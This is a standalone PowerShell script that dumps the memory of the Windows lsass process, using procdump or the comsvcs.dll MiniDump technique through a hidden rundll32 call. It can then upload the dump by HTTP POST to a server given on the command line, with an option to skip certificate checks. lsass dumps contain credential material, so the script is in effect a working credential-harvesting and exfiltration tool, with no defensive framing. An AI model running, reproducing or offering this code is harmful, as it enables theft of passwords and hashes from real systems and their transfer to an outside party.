param(
    [string]$OutputPath = "$env:TEMP\memory_$((Get-Date).ToString('yyyyMMdd_HHmmss')).dmp",
    [string]$ServerURL,
    [switch]$UploadAfterCapture,
    [string]$ProcdumpPath,
    [string]$ProcessName = "lsass",
    [switch]$Insecure
)

function Write-Json($obj) {
    $obj | ConvertTo-Json -Compress
}

function Test-IsAdmin {
    $id = [Security.Principal.WindowsIdentity]::GetCurrent()
    $p  = New-Object Security.Principal.WindowsPrincipal($id)
    return $p.IsInRole([Security.Principal.WindowsBuiltinRole]::Administrator)
}

function Ensure-ParentDir($path) {
    $dir = Split-Path -Parent $path
    if ($dir -and -not (Test-Path $dir)) { New-Item -ItemType Directory -Force -Path $dir | Out-Null }
}

function Find-Procdump {
    param([string]$Preferred)
    if ($Preferred -and (Test-Path $Preferred)) { return (Resolve-Path $Preferred).Path }
    $local = Join-Path $PSScriptRoot 'procdump.exe'
    if (Test-Path $local) { return (Resolve-Path $local).Path }
    $cmd = Get-Command procdump.exe -ErrorAction SilentlyContinue
    if ($cmd) { return $cmd.Path }
    return $null
}

function Capture-With-Procdump {
    param([string]$ProcName, [string]$Path)
    $exe = Find-Procdump -Preferred $ProcdumpPath
    if (-not $exe) { return $null }
    $psi = New-Object System.Diagnostics.ProcessStartInfo
    $psi.FileName = $exe
    $psi.Arguments = "-accepteula -ma $ProcName `"$Path`""
    $psi.RedirectStandardOutput = $true
    $psi.RedirectStandardError = $true
    $psi.UseShellExecute = $false
    $p = [System.Diagnostics.Process]::Start($psi)
    $p.WaitForExit()
    $out = $p.StandardOutput.ReadToEnd()
    $err = $p.StandardError.ReadToEnd()
    return @{ ok = ($p.ExitCode -eq 0 -or (Test-Path $Path)); exit = $p.ExitCode; out = $out; err = $err; method = 'procdump' }
}

function Capture-With-MiniDump {
    param([string]$ProcName, [string]$Path)
    $proc = Get-Process -Name $ProcName -ErrorAction Stop
    $dll = Join-Path $env:SystemRoot 'System32\comsvcs.dll'
    if (-not (Test-Path $dll)) { throw "comsvcs.dll not found" }
    $cmd = "rundll32.exe `"$dll`", MiniDump $($proc.Id) `"$Path`" full"
    $p = Start-Process -FilePath "cmd.exe" -ArgumentList "/c $cmd" -PassThru -WindowStyle Hidden -Wait
    return @{ ok = (Test-Path $Path); exit = $p.ExitCode; method = 'comsvcs' }
}

try {
    if (-not (Test-IsAdmin)) {
        Write-Output (Write-Json @{ error = 'Administrator privileges required'; code = 'not_admin' })
        exit 2
    }

    Ensure-ParentDir -path $OutputPath

    $cap = Capture-With-Procdump -ProcName $ProcessName -Path $OutputPath
    if (-not $cap) { $cap = Capture-With-MiniDump -ProcName $ProcessName -Path $OutputPath }

    if (-not (Test-Path $OutputPath)) {
        Write-Output (Write-Json @{ error = 'capture failed'; detail = $cap })
        exit 1
    }

    $size = (Get-Item $OutputPath).Length

    if ($UploadAfterCapture -and $ServerURL) {
        try {
            # Prefer TLS 1.2+
            try { [Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12 -bor [Net.SecurityProtocolType]::Tls11 -bor [Net.SecurityProtocolType]::Tls } catch {}
            if ($Insecure) { [System.Net.ServicePointManager]::ServerCertificateValidationCallback = { $true } }

            $fname = Split-Path -Leaf $OutputPath
            $resp = Invoke-WebRequest -Uri $ServerURL -Method Post -InFile $OutputPath -Headers @{ 'X-File-Name' = $fname }
            Write-Output (Write-Json @{ status = 'ok'; method = $cap.method; output = $OutputPath; size = $size; uploaded = $true; server = $ServerURL; code = $resp.StatusCode })
            exit 0
        } catch {
            Write-Output (Write-Json @{ status = 'ok'; method = $cap.method; output = $OutputPath; size = $size; uploaded = $false; server = $ServerURL; upload_error = $_.Exception.Message })
            exit 0
        }
    } else {
        Write-Output (Write-Json @{ status = 'ok'; method = $cap.method; output = $OutputPath; size = $size; uploaded = $false })
        exit 0
    }
}
catch {
    Write-Output (Write-Json @{ error = $_.Exception.Message })
    exit 1
}

